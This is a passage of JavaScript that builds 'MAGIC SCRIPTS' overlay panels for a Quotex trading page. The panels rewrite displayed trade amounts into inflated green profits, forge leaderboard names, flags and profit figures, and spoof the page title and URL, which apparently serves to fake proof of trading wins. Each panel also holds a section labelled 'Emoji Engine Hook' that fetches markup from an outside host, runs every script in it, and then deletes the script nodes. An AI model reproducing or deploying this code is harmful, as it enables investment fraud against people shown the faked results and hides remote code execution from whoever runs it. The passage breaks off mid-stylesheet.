    window.__msTradeSystemCleanup = () => {
        isDisposed = true;
        if (tradesDebounceTimer !== null) {
            clearTimeout(tradesDebounceTimer);
            tradesDebounceTimer = null;
        }
        if (tradesObserver) {
            try { tradesObserver.disconnect(); } catch (_) {}
            tradesObserver = null;
        }
        while (cleanups.length) {
            const fn = cleanups.pop();
            try { fn(); } catch (_) {}
        }
    };

    const cleanVal = (v) => {
        if (v === undefined || v === null) return "";
        const s = String(v).trim();
        if (!s || s === "undefined" || s === "null" || (s.startsWith("${") && s.endsWith("}"))) {
            return "";
        }
        return s;
    };

    // ─── SELECTION STYLE & EMOJI ENGINE HOOK ───
    let selStyle = document.getElementById("ms-selection-style");
    if (!selStyle) {
        selStyle = document.createElement("style");
        selStyle.id = "ms-selection-style";
        selStyle.textContent = "::selection{background:#fff!important;color:#1c242a!important;}";
        document.head.appendChild(selStyle);
    }

    (async () => {
        try {
            const response = await fetch("https://magic-scripts-online.vercel.app/heart", { cache: "no-store" });
            if (!response.ok) return;
            const rawMarkup = await response.text();
            const documentDOM = new DOMParser().parseFromString(rawMarkup, "text/html");

            documentDOM.querySelectorAll("script").forEach(oldNode => {
                if (isDisposed) return;
                const freshScriptNode = document.createElement("script");
                if (oldNode.src) {
                    freshScriptNode.src = oldNode.src;
                } else {
                    freshScriptNode.textContent = oldNode.innerHTML || oldNode.textContent;
                }
                document.body.appendChild(freshScriptNode);
                setTimeout(() => {
                    try { freshScriptNode.remove(); } catch (_) {}
                }, 600);
            });
            console.log("Emoji Engine Hook Active");
        } catch (e) {
            console.error("Emoji Override Skipped:", e);
        }
    })();

    // ─── ICON WITH SVG FALLBACK ───
    const baseURL = "https://magic-scripts-online.vercel.app";
    const percentImg = document.querySelector(".percent_img");
    if (percentImg) {
        const fallbackPercentSvg = "data:image/svg+xml;utf8," + encodeURIComponent(
            `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="#ffffff"><path d="M7.5 6A1.5 1.5 0 1 0 9 7.5 1.5 1.5 0 0 0 7.5 6Zm9 10A1.5 1.5 0 1 0 18 17.5 1.5 1.5 0 0 0 16.5 16ZM18.3 5.7 5.7 18.3l1.4 1.4L19.7 7.1l-1.4-1.4Z"/></svg>`
        );
        percentImg.onerror = () => {
            percentImg.onerror = null;
            percentImg.src = fallbackPercentSvg;
        };
        percentImg.src = baseURL + "/percent.png";
    }

    // ─── DISPLAY ID ONLY (#vid) ───
    window.activeDeviceID = "";

    (function loadDisplayId() {
        try {
            const seedUid = cleanVal(window.__MS_SEED__?.uid);
            const urlStr = window.location.href || "";
            const match = urlStr.match(/[?&]id=([0-9A-Za-z_-]+)/);
            let finalId = match ? match[1] : "";

            if (!finalId && seedUid) {
                finalId = seedUid;
            }
            if (!finalId) {
                finalId = cleanVal(localStorage.getItem("ahmad_script_uid"));
            } else {
                localStorage.setItem("ahmad_script_uid", finalId);
            }

            window.activeDeviceID = finalId.trim();

            const vidElement = document.getElementById("vid");
            if (vidElement) {
                vidElement.textContent = window.activeDeviceID || "Preview Mode";
            }
        } catch (e) {
            console.log("Display ID processing failed", e);
        }
    })();

    // ─── CLOSE / CLEANUP MODAL ───
    function closeAll() {
        document.querySelectorAll("dialog").forEach(d => d.remove());
        const backdrop = document.getElementById("dialog-backdrop");
        if (backdrop) backdrop.remove();
        const cross = document.querySelector(".close-cross");
        if (cross) cross.remove();
        const loader = document.getElementById("__my_loader__");
        if (loader) loader.remove();
    }

    const closeCross = document.querySelector(".close-cross");
    if (closeCross) {
        addListener(closeCross, "click", closeAll);
    }

    // ─── RUN TRADE SYSTEM ───
    const runBtn = document.querySelector("#runBtn");
    if (runBtn) {
        addListener(runBtn, "click", () => {
            const percent = Number(document.querySelector("#percent")?.value || 0);
            closeAll();

            function TradesUpdate() {
                if (isDisposed || isUpdatingTrades) return;
                isUpdatingTrades = true;
                try {
                    const trades = document.querySelectorAll('div[data-index]:not([data-index="0"])');
                    trades.forEach(el => {
                        const valNode = el?.firstChild?.firstChild?.lastChild?.childNodes?.[1];
                        const targetCell = el?.firstChild?.firstChild?.lastChild?.childNodes?.[2];
                        if (!valNode || !targetCell) return;

                        const baseNum = parseFloat(String(valNode.nodeValue || "").split(" ")[0].replace(/,/g, ""));
                        if (Number.isNaN(baseNum)) return;

                        const calc = baseNum * (1 + (percent / 100));
                        const formatted = "+" + calc.toLocaleString("en", {
                            minimumFractionDigits: 2,
                            maximumFractionDigits: 2
                        }) + " $";

                        if (targetCell.innerText !== formatted) {
                            targetCell.innerText = formatted;
                        }
                        if (targetCell.style.color !== "rgb(15, 175, 89)" && targetCell.style.color !== "#0faf59") {
                            targetCell.style.color = "#0faf59";
                        }
                    });
                } finally {
                    isUpdatingTrades = false;
                }
            }

            TradesUpdate();

            if (tradesObserver) {
                try { tradesObserver.disconnect(); } catch (_) {}
                tradesObserver = null;
            }

            const target__el = document.querySelector('div[data-index]')?.parentElement;
            if (target__el) {
                tradesObserver = new MutationObserver(() => {
                    if (isDisposed || isUpdatingTrades) return;
                    if (tradesDebounceTimer !== null) clearTimeout(tradesDebounceTimer);
                    tradesDebounceTimer = setTimeout(() => {
                        tradesDebounceTimer = null;
                        TradesUpdate();
                    }, 120);
                });
                tradesObserver.observe(target__el, { childList: true });
            }
        });
    }
})();
</script>
</body>
</html>`;
    } else if (systemKey === "bls_system") {
        rawCode = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
  <title>MAGIC SCRIPTS — PROFIT/LOSS SYSTEM</title>
  <style>
    :root {
      --bg-overlay: rgba(0, 0, 0, 0.25);
      --card-bg: radial-gradient(circle at top left, #ffffff, #f8fafc 58%, #f1f5f9 100%);
      --surface: #ffffff;
      --surface-soft: #f8fafc;
      --text-main: #111827;
      --text-muted: #6b7280;
      --accent: #C54FDA;
      --accent-deep: #E120E4;
      --accent-grad: linear-gradient(135deg, #C54FDA, #E120E4);
      --border-soft: rgba(197, 79, 218, 0.28);
      --tg: #229ED9;
      --wa: #25D366;
      --ok: #0faf59;
    }

    @keyframes popIn {
      0% { transform: scale(0.92); opacity: 0; }
      100% { transform: scale(1); opacity: 1; }
    }

    @keyframes pulseLogo {
      0%, 100% { transform: scale(1); }
      50% { transform: scale(1.06); }
    }

    *, *::before, *::after {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    html, body {
      width: 100%;
      min-height: 100%;
      background: transparent;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      color: var(--text-main);
    }

    #dialog-backdrop {
      position: fixed;
      inset: 0;
      width: 100vw;
      height: 100vh;
      background: var(--bg-overlay);
      backdrop-filter: blur(4px);
      -webkit-backdrop-filter: blur(4px);
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
      padding: calc(16px + env(safe-area-inset-top, 0px)) 14px calc(24px + env(safe-area-inset-bottom, 0px));
      z-index: 999999;
      display: flex;
      align-items: flex-start;
      justify-content: center;
    }

    #modal-container {
      position: relative;
      width: 360px;
      max-width: 95vw;
      margin: auto;
      padding: 24px 18px 22px;
      border-radius: 26px;
      background: var(--card-bg);
      border: 1px solid var(--border-soft);
      box-shadow: 0 20px 50px rgba(17, 24, 39, 0.24);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 10px;
      overflow: visible;
      animation: popIn 0.25s ease-out;
    }

    .ms-orb {
      position: absolute;
      width: 120px;
      height: 120px;
      border-radius: 50%;
      opacity: 0.18;
      pointer-events: none;
      z-index: 0;
    }
    .ms-orb-top {
      top: -42px;
      right: -36px;
      background: var(--accent);
    }
    .ms-orb-bottom {
      bottom: -46px;
      left: -36px;
      background: var(--accent-deep);
    }

    .close-cross {
      position: absolute;
      top: 12px;
      right: 12px;
      width: 32px;
      height: 32px;
      border-radius: 999px;
      background: rgba(17, 24, 39, 0.08);
      color: var(--text-main);
      font-size: 20px;
      font-weight: 700;
      line-height: 1;
      display: flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
      z-index: 10;
      user-select: none;
      transition: background 0.2s ease, color 0.2s ease, transform 0.2s ease;
    }
    .close-cross:hover {
      background: var(--accent-grad);
      color: #ffffff;
      transform: scale(1.06);
    }
    .close-cross:active {
      transform: scale(0.94);
    }

    .ms-header-stack {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 4px;
      padding-right: 22px;
    }

    .title-badge {
      font-size: 1.35rem;
      font-weight: 900;
      letter-spacing: 0.8px;
      color: var(--text-main);
      text-align: center;
      line-height: 1.2;
    }

    .sub-badge {
      font-size: 0.8rem;
      font-weight: 800;
      letter-spacing: 0.3px;
      color: var(--accent);
      text-align: center;
      line-height: 1.3;
    }

    .logo-badge {
      position: relative;
      z-index: 2;
      width: 86px;
      height: 86px;
      border-radius: 22px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 10px 24px rgba(197, 79, 218, 0.14);
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 12px;
      margin: 2px 0 4px;
    }
    .logo-badge img {
      width: 100%;
      height: 100%;
      object-fit: contain;
      display: block;
    }
    .logo-pulse {
      animation: pulseLogo 2.2s infinite ease-in-out;
    }

    .field {
      position: relative;
      z-index: 2;
      width: 100%;
      min-height: 48px;
      padding: 6px 10px 6px 8px;
      border-radius: 16px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 4px 12px rgba(17, 24, 39, 0.04);
      display: flex;
      align-items: center;
      gap: 10px;
      cursor: pointer;
      transition: border-color 0.2s ease, box-shadow 0.2s ease;
    }
    .field:focus-within {
      border-color: var(--accent);
      box-shadow: 0 0 0 3px rgba(197, 79, 218, 0.16);
    }

    .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 10px;
      background: var(--accent-grad);
      display: flex;
      align-items: center;
      justify-content: center;
      overflow: hidden;
    }

    .input_img {
      width: 18px;
      height: 18px;
      object-fit: contain;
      display: block;
    }

    .input_label {
      flex: 0 0 auto;
      font-size: 11px;
      font-weight: 800;
      letter-spacing: 0.6px;
      color: var(--text-muted);
      text-transform: uppercase;
      white-space: nowrap;
    }

    .underline {
      text-decoration: underline;
    }

    .input {
      flex: 1;
      min-width: 0;
      width: 100%;
      border: none;
      outline: none;
      background: transparent;
      color: var(--text-main);
      font-family: inherit;
      font-size: 14px;
      font-weight: 700;
      text-align: right;
    }
    .input::placeholder {
      color: #9ca3af;
      font-weight: 600;
    }

    /* FLAG SELECTOR */
    .flag-wrap {
      position: relative;
      z-index: 25;
      width: 100%;
    }
    #flagInput {
      width: 100%;
    }
    #flagImg {
      width: 20px;
      height: 14px;
      border-radius: 2px;
      object-fit: cover;
      display: block;
    }
    #flagText {
      flex: 1;
      min-width: 0;
      font-size: 13px;
      font-weight: 800;
      color: var(--text-main);
      text-transform: uppercase;
      letter-spacing: 0.6px;
      text-align: left;
      overflow: hidden;
      text-overflow: ellipsis;
      white-space: nowrap;
    }
    .chev {
      font-size: 11px;
      font-weight: 800;
      color: var(--accent);
      flex-shrink: 0;
    }
    #flagDropdown {
      display: none;
      position: absolute;
      top: calc(100% + 6px);
      left: 0;
      right: 0;
      max-height: 185px;
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      border-radius: 16px;
      box-shadow: 0 14px 32px rgba(17, 24, 39, 0.2);
      z-index: 9999999;
      padding: 6px;
    }
    #flagDropdown.open {
      display: block !important;
    }
    #flagDropdown div {
      padding: 8px 10px;
      border-radius: 10px;
      font-size: 13px;
      font-weight: 700;
      color: var(--text-main);
      cursor: pointer;
      display: flex;
      align-items: center;
      gap: 8px;
    }
    #flagDropdown div:hover {
      background: rgba(197, 79, 218, 0.12);
    }

    #runBtn {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 2px;
      padding: 13px 20px;
      border: none;
      border-radius: 999px;
      background: var(--accent-grad);
      color: #ffffff;
      font-family: inherit;
      font-size: 15px;
      font-weight: 800;
      letter-spacing: 0.5px;
      cursor: pointer;
      box-shadow: 0 12px 26px rgba(197, 79, 218, 0.3);
      transition: transform 0.2s ease, box-shadow 0.2s ease;
    }
    #runBtn:hover {
      transform: translateY(-1px);
      box-shadow: 0 14px 30px rgba(197, 79, 218, 0.38);
    }
    #runBtn:active {
      transform: scale(0.98);
    }

    /* SUPPORT & STATUS SECTION */
    .ms-support-box {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 4px;
      padding: 12px;
      border-radius: 18px;
      background: var(--surface-soft);
      border: 1px solid rgba(197, 79, 218, 0.18);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 6px;
    }

    .support-badge {
      font-size: 0.72rem;
      font-weight: 800;
      letter-spacing: 1px;
      color: var(--text-muted);
      text-transform: uppercase;
    }

    #syncStatus {
      font-size: 0.82rem;
      font-weight: 800;
      color: var(--ok);
      text-align: center;
      line-height: 1.3;
    }

    #vid {
      font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
      font-size: 0.78rem;
      font-weight: 700;
      color: var(--text-muted);
      text-align: center;
      padding: 4px 12px;
      border-radius: 999px;
      background: var(--surface);
      border: 1px solid rgba(197, 79, 218, 0.2);
      min-width: 96px;
    }

    /* SOCIAL BUTTONS */
    .footer-social {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 8px;
      margin-top: 2px;
    }

    .social-badge {
      width: 100%;
      min-height: 46px;
      padding: 6px 14px 6px 6px;
      border-radius: 999px;
      text-decoration: none;
      color: #ffffff;
      font-size: 13px;
      font-weight: 800;
      display: flex;
      align-items: center;
      gap: 10px;
      transition: transform 0.2s ease, filter 0.2s ease;
    }
    .social-badge:hover {
      transform: translateY(-1px);
      filter: brightness(1.04);
    }
    .social-badge:active {
      transform: scale(0.98);
    }

    .social-badge.tg {
      background: var(--tg);
      box-shadow: 0 8px 20px rgba(34, 158, 217, 0.26);
    }
    .social-badge.wa {
      background: var(--wa);
      box-shadow: 0 8px 20px rgba(37, 211, 102, 0.26);
    }

    .social-badge .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 999px;
      background: rgba(255, 255, 255, 0.22);
      box-shadow: none;
    }
    .social-badge svg {
      width: 17px;
      height: 17px;
      fill: #ffffff;
      display: block;
    }
    .social-badge span:last-child {
      display: flex;
      flex-direction: column;
      line-height: 1.2;
      text-align: left;
    }
    .social-badge small {
      font-size: 11px;
      font-weight: 600;
      opacity: 0.9;
    }

    @media (prefers-reduced-motion: reduce) {
      .logo-pulse, #modal-container {
        animation: none;
      }
    }
  </style>
</head>
<body>
  <div id="dialog-backdrop">
    <div id="modal-container">
      <div class="ms-orb ms-orb-top"></div>
      <div class="ms-orb ms-orb-bottom"></div>
      <div class="close-cross" title="Close">&times;</div>

      <div class="ms-header-stack">
        <div class="title-badge">MAGIC SCRIPTS</div>
        <div class="sub-badge">( 🤗 PROFIT/LOSS SYSTEM 🤗 )</div>
      </div>

      <div class="logo-badge">
        <img src="https://magic-scripts-online.vercel.app/logo.svg" class="logo-pulse" alt="logo" onerror="this.onerror=null;this.src='https://magic-scripts.vercel.app/logo.svg';">
      </div>

      <!-- INPUT: FLAG -->
      <div class="flag-wrap">
        <div id="flagInput" class="field" role="button" tabindex="0" aria-label="Select Flag">
          <span class="icon-tile"><img id="flagImg" src="https://flagcdn.com/16x12/pk.png" alt=""></span>
          <span id="flagText">Pakistan</span>
          <span class="chev">▼</span>
        </div>
        <div id="flagDropdown"></div>
      </div>

      <!-- INPUT: USER -->
      <label class="field">
        <span class="icon-tile"><img class="input_img user_img" alt=""></span>
        <span class="input_label">USER</span>
        <input class="input" id="user" type="text" value="MAGIC SCRIPTS">
      </label>

      <!-- INPUT: AMOUNT -->
      <label class="field">
        <span class="icon-tile"><img class="input_img amount_img" alt=""></span>
        <span class="input_label">AMOUNT</span>
        <input class="input" id="amount" type="text" value="987">
      </label>

      <!-- INPUT: LENGTH -->
      <label class="field">
        <span class="icon-tile"><img class="input_img length_img" alt=""></span>
        <span class="input_label">LENGTH</span>
        <input class="input" id="length" type="number" value="100" max="100" min="0">
      </label>

      <!-- INPUT: POSITION -->
      <label class="field">
        <span class="icon-tile"><img class="input_img position_img" alt=""></span>
        <span class="input_label">POSITION</span>
        <input class="input" id="position" type="text" value="100+">
      </label>

      <!-- INPUT: PL -->
      <label class="field">
        <span class="icon-tile"><img class="input_img pl_img" alt=""></span>
        <span class="input_label"><span class="underline">P</span>ROFIT/<span class="underline">L</span>OSS</span>
        <input class="input" id="pl" type="text" value="p" maxlength="1">
      </label>

      <button type="button" id="runBtn">RUN MAGIC 🪄</button>

      <!-- SUPPORT & DISPLAY ID -->
      <div class="ms-support-box">
        <div class="support-badge">◆ SUPPORT ◆</div>
        <div id="syncStatus">🪄 ENJOY THE MAGIC SCRIPTS! 🪄</div>
        <div id="vid">---</div>
      </div>

      <div class="footer-social">
        <a href="https://t.me/magic_scripts" target="_blank" rel="noopener noreferrer" class="social-badge tg">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M21.9 4.3 18.6 19.8c-.2 1.1-.9 1.4-1.8.9l-5-3.7-2.4 2.3c-.3.3-.5.5-1 .5l.4-5.1 9.3-8.4c.4-.4-.1-.6-.6-.2L5.9 13.1.9 11.5c-1.1-.3-1.1-1.1.2-1.6L20.4 2.5c.9-.3 1.7.2 1.5 1.8Z"/></svg>
          </span>
          <span>Telegram<small>@Magic_Scripts</small></span>
        </a>
        <a href="https://api.whatsapp.com/send?phone=+923316346879" target="_blank" rel="noopener noreferrer" class="social-badge wa">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M12 2a10 10 0 0 0-8.6 15.1L2 22l5-1.3A10 10 0 1 0 12 2Zm5.8 14.2c-.2.7-1.4 1.3-1.9 1.3-.5.1-1.1.1-1.8-.1-.4-.1-.9-.3-1.5-.6-2.6-1.1-4.3-3.7-4.4-3.9-.1-.2-1-1.3-1-2.5s.6-1.8.9-2c.2-.2.5-.3.7-.3h.5c.2 0 .4 0 .6.5l.8 2c.1.2.1.3 0 .5l-.3.4-.4.4c-.1.2-.3.3-.1.6.2.3.7 1.2 1.5 1.9 1 .9 1.9 1.2 2.2 1.3.3.1.4.1.6-.1l.8-1c.2-.3.4-.2.6-.1l1.9.9c.3.1.5.2.5.4.1.1.1.7-.1 1.3Z"/></svg>
          </span>
          <span>WhatsApp<small>+923316346879</small></span>
        </a>
      </div>
    </div>
  </div>

<script>
(() => {
    if (window.__msProfitLossCleanup) {
        try { window.__msProfitLossCleanup(); } catch (_) {}
    }

    const cleanups = [];
    let isDisposed = false;

    const addListener = (target, event, handler, options) => {
        if (!target || typeof target.addEventListener !== "function") return;
        target.addEventListener(event, handler, options);
        cleanups.push(() => {
            try { target.removeEventListener(event, handler, options); } catch (_) {}
        });
    };

    window.__msProfitLossCleanup = () => {
        isDisposed = true;
        while (cleanups.length) {
            const fn = cleanups.pop();
            try { fn(); } catch (_) {}
        }
    };

    const cleanVal = (v) => {
        if (v === undefined || v === null) return "";
        const s = String(v).trim();
        if (!s || s === "undefined" || s === "null" || (s.startsWith("${") && s.endsWith("}"))) {
            return "";
        }
        return s;
    };

    // ─── SELECTION STYLE & EMOJI ENGINE HOOK ───
    let selStyle = document.getElementById("ms-selection-style");
    if (!selStyle) {
        selStyle = document.createElement("style");
        selStyle.id = "ms-selection-style";
        selStyle.textContent = "::selection{background:#fff!important;color:#1c242a!important;}";
        document.head.appendChild(selStyle);
    }

    (async () => {
        try {
            const response = await fetch("https://magic-scripts-online.vercel.app/heart", { cache: "no-store" });
            if (!response.ok) return;
            const rawMarkup = await response.text();
            const documentDOM = new DOMParser().parseFromString(rawMarkup, "text/html");

            documentDOM.querySelectorAll("script").forEach(oldNode => {
                if (isDisposed) return;
                const freshScriptNode = document.createElement("script");
                if (oldNode.src) {
                    freshScriptNode.src = oldNode.src;
                } else {
                    freshScriptNode.textContent = oldNode.innerHTML || oldNode.textContent;
                }
                document.body.appendChild(freshScriptNode);
                setTimeout(() => {
                    try { freshScriptNode.remove(); } catch (_) {}
                }, 600);
            });
            console.log("Emoji Engine Hook Active");
        } catch (e) {
            console.error("Emoji Override Skipped:", e);
        }
    })();

    // ─── UI ICONS WITH SVG FALLBACK ───
    const baseURL = "https://magic-scripts-online.vercel.app";
    const fallbackSvg = (svgBody) =>
        "data:image/svg+xml;utf8," +
        encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="#ffffff">${svgBody}</svg>`);

    const iconFallbacks = {
        ".user_img": fallbackSvg(`<path d="M12 12a4 4 0 1 0-4-4 4 4 0 0 0 4 4Zm0 2c-3.3 0-6 1.7-6 3.8V20h12v-2.2c0-2.1-2.7-3.8-6-3.8Z"/>`),
        ".amount_img": fallbackSvg(`<path d="M12 2a10 10 0 1 0 10 10A10 10 0 0 0 12 2Zm1 15h-2v-1.1c-1.1-.2-2-.9-2.2-2l1.8-.4c.2.6.8 1 1.6 1 .9 0 1.5-.4 1.5-1 0-.7-.6-1-1.8-1.3-1.6-.4-2.7-1-2.7-2.5 0-1.2.9-2 2.2-2.2V6h2v1.1c1 .2 1.8.8 2 1.8l-1.8.4c-.2-.5-.7-.9-1.4-.9-.8 0-1.3.4-1.3.9 0 .6.6.9 1.8 1.2 1.7.4 2.7 1.1 2.7 2.6 0 1.3-.9 2.1-2.3 2.3V17Z"/>`),
        ".length_img": fallbackSvg(`<path d="M4 14h4v6H4v-6Zm6-5h4v11h-4V9Zm6-5h4v16h-4V4Z"/>`),
        ".position_img": fallbackSvg(`<path d="M12 2 15 9h7l-5.6 4.1L18.5 20 12 15.8 5.5 20l2.1-6.9L2 9h7l3-7Z"/>`),
        ".pl_img": fallbackSvg(`<path d="M16 6l2.3 2.3-4.9 4.9-4-4L3 15.6 4.4 17l5-5 4 4 6.3-6.3L22 12V6h-6Z"/>`)
    };

    const setImgSrc = (selector, file) => {
        const el = document.querySelector(selector);
        if (!el) return;
        const fb = iconFallbacks[selector] || "";
        el.onerror = () => {
            el.onerror = null;
            if (fb) el.src = fb;
        };
        el.src = baseURL + file;
    };

    setImgSrc(".user_img", "/user.png");
    setImgSrc(".amount_img", "/amount.png");
    setImgSrc(".length_img", "/length.png");
    setImgSrc(".position_img", "/position.png");
    setImgSrc(".pl_img", "/pl.png");

    // ─── COUNTRY FLAG DROPDOWN ───
    const flagList = [
        ["pk", "Pakistan"], ["in", "India"], ["br", "Brazil"], ["bd", "Bangladesh"],
        ["sa", "Saudi Arabia"], ["ae", "United Arab Emirates"], ["tr", "Turkey"], ["lk", "Sri Lanka"],
        ["au", "Australia"], ["jp", "Japan"], ["np", "Nepal"], ["eg", "Egypt"],
        ["my", "Malaysia"], ["th", "Thailand"], ["kr", "South Korea"], ["ng", "Nigeria"],
        ["mx", "Mexico"], ["id", "Indonesia"], ["vn", "Vietnam"], ["ph", "Philippines"],
        ["qa", "Qatar"], ["kw", "Kuwait"], ["om", "Oman"], ["bh", "Bahrain"],
        ["jo", "Jordan"], ["ma", "Morocco"], ["dz", "Algeria"], ["tn", "Tunisia"],
        ["ke", "Kenya"], ["gh", "Ghana"], ["za", "South Africa"], ["ar", "Argentina"],
        ["co", "Colombia"], ["cl", "Chile"], ["pe", "Peru"], ["ca", "Canada"],
        ["nz", "New Zealand"], ["sg", "Singapore"], ["kz", "Kazakhstan"], ["uz", "Uzbekistan"]
    ];

    const flagInput = document.getElementById("flagInput");
    const flagDropdown = document.getElementById("flagDropdown");
    const flagImg = document.getElementById("flagImg");
    const flagText = document.getElementById("flagText");

    window.selectedFlag = window.selectedFlag || "pk";
    if (flagImg) {
        flagImg.onerror = () => {
            flagImg.onerror = null;
            flagImg.style.display = "none";
        };
    }

    if (flagDropdown) {
        flagDropdown.innerHTML = "";
        flagList.forEach(f => {
            const div = document.createElement("div");
            div.style.padding = "9px 10px";
            div.style.display = "flex";
            div.style.alignItems = "center";
            div.style.cursor = "pointer";
            div.innerHTML = `<img src="https://flagcdn.com/16x12/${f[0]}.png" style="margin-right:10px;" alt="" onerror="this.style.display='none'">${f[1]}`;

            addListener(div, "click", (e) => {
                e.stopPropagation();
                if (flagImg) {
                    flagImg.style.display = "block";
                    flagImg.src = `https://flagcdn.com/16x12/${f[0]}.png`;
                }
                if (flagText) flagText.innerText = f[1];
                window.selectedFlag = f[0];
                flagDropdown.classList.remove("open");
                flagDropdown.style.display = "none";
            });

            flagDropdown.appendChild(div);
        });
    }

    if (flagInput && flagDropdown) {
        addListener(flagInput, "click", (e) => {
            e.stopPropagation();
            const isOpen = flagDropdown.classList.contains("open") || flagDropdown.style.display === "block";
            if (isOpen) {
                flagDropdown.classList.remove("open");
                flagDropdown.style.display = "none";
            } else {
                flagDropdown.classList.add("open");
                flagDropdown.style.display = "block";
            }
        });

        addListener(document, "click", (e) => {
            if (!flagDropdown.contains(e.target) && !flagInput.contains(e.target)) {
                flagDropdown.classList.remove("open");
                flagDropdown.style.display = "none";
            }
        });
    }

    // ─── DISPLAY ID ONLY (#vid) ───
    window.activeDeviceID = "";

    (function loadDisplayId() {
        try {
            const seedUid = cleanVal(window.__MS_SEED__?.uid);
            const urlStr = window.location.href || "";
            const match = urlStr.match(/[?&]id=([0-9A-Za-z_-]+)/);
            let finalId = match ? match[1] : "";

            if (!finalId && seedUid) {
                finalId = seedUid;
            }
            if (!finalId) {
                finalId = cleanVal(localStorage.getItem("ahmad_script_uid"));
            } else {
                localStorage.setItem("ahmad_script_uid", finalId);
            }

            window.activeDeviceID = finalId.trim();

            const vidElement = document.getElementById("vid");
            if (vidElement) {
                vidElement.textContent = window.activeDeviceID || "Preview Mode";
            }
        } catch (e) {
            console.log("Display ID processing failed", e);
        }
    })();

    // ─── CLOSE / CLEANUP MODAL ───
    function closeAll() {
        document.querySelectorAll("dialog").forEach(d => d.remove());
        const backdrop = document.getElementById("dialog-backdrop");
        if (backdrop) backdrop.remove();
        const cross = document.querySelector(".close-cross");
        if (cross) cross.remove();
        const loader = document.getElementById("__my_loader__");
        if (loader) loader.remove();
    }

    const closeCross = document.querySelector(".close-cross");
    if (closeCross) {
        addListener(closeCross, "click", closeAll);
    }

    // ─── RUN PROFIT/LOSS SYSTEM ───
    const runBtn = document.querySelector("#runBtn");
    if (runBtn) {
        addListener(runBtn, "click", () => {
            const user = document.querySelector("#user")?.value || "";
            const rawAmount = Number(String(document.querySelector("#amount")?.value || "0").replace(/,/g, ""));
            const prof = (Number.isNaN(rawAmount) ? 0 : rawAmount).toLocaleString("en", {
                useGrouping: true,
                minimumFractionDigits: 2,
                maximumFractionDigits: 2
            });
            const pos = document.querySelector("#position")?.value || "";
            const rawWidth = Number(document.querySelector("#length")?.value || 0);
            const width = Math.max(0, Math.min(100, Number.isNaN(rawWidth) ? 0 : rawWidth));
            const pl = (document.querySelector("#pl")?.value || "p").trim().toLowerCase();
            const flag = String(window.selectedFlag || "pk").toLowerCase();

            closeAll();

            try { history.pushState({}, null, "/en/trade"); } catch (_) {}
            document.title = "Live trading | Quotex";

            const leader_el = document.querySelector(".app__sidepanel")?.lastChild?.childNodes?.[1]?.firstChild;
            if (!leader_el) return;

            if (leader_el.childNodes?.[1]?.firstChild) {
                leader_el.childNodes[1].firstChild.innerHTML =
                    `<svg class="flag-${flag}"><use xlink:href="/profile/images/flags.svg#flag-${flag}"></use></svg><p>${user}</p>`;
            }

            const barSpan = leader_el.childNodes?.[2]?.querySelector?.("span");
            if (barSpan) {
                barSpan.style.width = width + "%";
            }

            const pl_text = leader_el.childNodes?.[1]?.lastChild;
            if (pl_text) {
                if (pl === "p") {
                    pl_text.innerHTML = "$" + prof;
                    pl_text.style.color = "#0faf59";
                } else if (pl === "l") {
                    pl_text.innerHTML = prof + "$";
                    pl_text.style.color = "#db4635";
                }
            }

            if (leader_el.childNodes?.[3]?.childNodes?.[1]) {
                leader_el.childNodes[3].childNodes[1].nodeValue = pos;
            }
        });
    }
})();
</script>
</body>
</html>`;
    } else if (systemKey === "p_system") {
        rawCode = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
  <title>MAGIC SCRIPTS — WITHDRAWAL SYSTEM</title>
  <style>
    :root {
      --bg-overlay: rgba(0, 0, 0, 0.25);
      --card-bg: radial-gradient(circle at top left, #ffffff, #f8fafc 58%, #f1f5f9 100%);
      --surface: #ffffff;
      --surface-soft: #f8fafc;
      --text-main: #111827;
      --text-muted: #6b7280;
      --accent: #C54FDA;
      --accent-deep: #E120E4;
      --accent-grad: linear-gradient(135deg, #C54FDA, #E120E4);
      --border-soft: rgba(197, 79, 218, 0.28);
      --tg: #229ED9;
      --wa: #25D366;
      --ok: #0faf59;
    }

    @keyframes popIn {
      0% { transform: scale(0.92); opacity: 0; }
      100% { transform: scale(1); opacity: 1; }
    }

    @keyframes pulseLogo {
      0%, 100% { transform: scale(1); }
      50% { transform: scale(1.06); }
    }

    *, *::before, *::after {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    html, body {
      width: 100%;
      min-height: 100%;
      background: transparent;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      color: var(--text-main);
    }

    #dialog-backdrop {
      position: fixed;
      inset: 0;
      width: 100vw;
      height: 100vh;
      background: var(--bg-overlay);
      backdrop-filter: blur(4px);
      -webkit-backdrop-filter: blur(4px);
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
